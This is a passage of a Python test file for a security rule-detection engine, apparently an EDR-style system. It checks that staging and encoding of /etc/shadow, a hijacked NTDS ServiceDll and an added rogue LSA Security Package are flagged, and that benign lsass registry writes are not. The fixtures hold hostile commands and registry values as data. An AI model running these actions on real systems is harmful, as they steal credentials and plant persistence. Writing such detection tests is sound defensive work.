        host_id=h1,
        start_us=101_000_000,
        attrs={"effective_command_line": "tar -czf /tmp/.stage.tgz /tmp/.db_dump.sql /etc/shadow"},
    )
    e_pipe, _ = db.add_edge(
        "SPAWN",
        p_bash,
        p_cat,
        host_id=h1,
        start_us=102_000_000,
        attrs={"effective_command_line": "cat /etc/shadow | base64 -w0"},
    )
    db_path = db.finalize()
    hits, _ = run_rule_detection(db_path, feature_version="v2", persist=False)
    hit_pairs = {(h.anchor_edge_id, h.rule_id) for h in hits}
    assert (e_readonly, "exec_powershell_scriptblock_or_impact_cmd") not in hit_pairs
    assert (e_stage, "exec_powershell_scriptblock_or_impact_cmd") in hit_pairs
    assert (e_pipe, "exec_powershell_scriptblock_or_impact_cmd") in hit_pairs


def test_v4_lsass_builtin_ntds_and_cap_registry_writes_excluded(tmp_path: Path) -> None:
    """Windows 内置 lsass.exe 写回默认 NTDS\\ServiceDll=ntdsa.dll 或 CentralizedAccessPolicies 不应误报；
    而篡改 NTDS\\ServiceDll 为外部路径或修改 Control\\Lsa\\Security Packages 仍必须命中。"""
    db = _MiniFactDB(tmp_path / "lsass_reg_fp.sqlite")
    h1 = db.add_entity("HOST", "host:win", "wks-fin-01")
    p_lsass = db.add_entity("PROCESS", "proc:lsass", "C:\\Windows\\System32\\lsass.exe", host_id=h1)
    p_reg = db.add_entity("PROCESS", "proc:reg", "C:\\Windows\\System32\\reg.exe", host_id=h1)

    r_ntds = db.add_entity(
        "REGISTRY",
        "reg:ntds",
        "HKLM\\System\\CurrentControlSet\\Services\\NTDS\\Parameters\\ServiceDll",
        host_id=h1,
    )
    r_cap = db.add_entity(
        "REGISTRY",
        "reg:cap",
        "HKLM\\System\\CurrentControlSet\\Control\\Lsa\\CentralizedAccessPolicies\\MaxDataSize",
        host_id=h1,
    )
    r_ssp = db.add_entity(
        "REGISTRY",
        "reg:ssp",
        "HKLM\\System\\CurrentControlSet\\Control\\Lsa\\Security Packages",
        host_id=h1,
    )

    e_benign_ntds, _ = db.add_edge(
        "MODIFY_REGISTRY",
        p_lsass,
        r_ntds,
        host_id=h1,
        start_us=100_000_000,
        attrs={"details": "%%systemroot%%\\system32\\ntdsa.dll"},
    )
    e_benign_cap, _ = db.add_edge(
        "MODIFY_REGISTRY",
        p_lsass,
        r_cap,
        host_id=h1,
        start_us=101_000_000,
        attrs={"details": "DWORD (0x00000000)"},
    )
    e_evil_ntds, _ = db.add_edge(
        "MODIFY_REGISTRY",
        p_lsass,
        r_ntds,
        host_id=h1,
        start_us=102_000_000,
        attrs={"details": "C:\\Users\\Public\\evil_ntds.dll"},
    )
    e_evil_ssp, _ = db.add_edge(
        "MODIFY_REGISTRY",
        p_reg,
        r_ssp,
        host_id=h1,
        start_us=103_000_000,
        attrs={"details": "kerberos msv1_0 evilssp"},
    )

    db_path = db.finalize()
    hits, _ = run_rule_detection(db_path, feature_version="v2", persist=False)
    hit_pairs = {(h.anchor_edge_id, h.rule_id) for h in hits}
    assert (e_benign_ntds, "reg_persistence_or_defense_modify") not in hit_pairs
    assert (e_benign_cap, "reg_persistence_or_defense_modify") not in hit_pairs
    assert (e_evil_ntds, "reg_persistence_or_defense_modify") in hit_pairs
    assert (e_evil_ssp, "reg_persistence_or_defense_modify") in hit_pairs
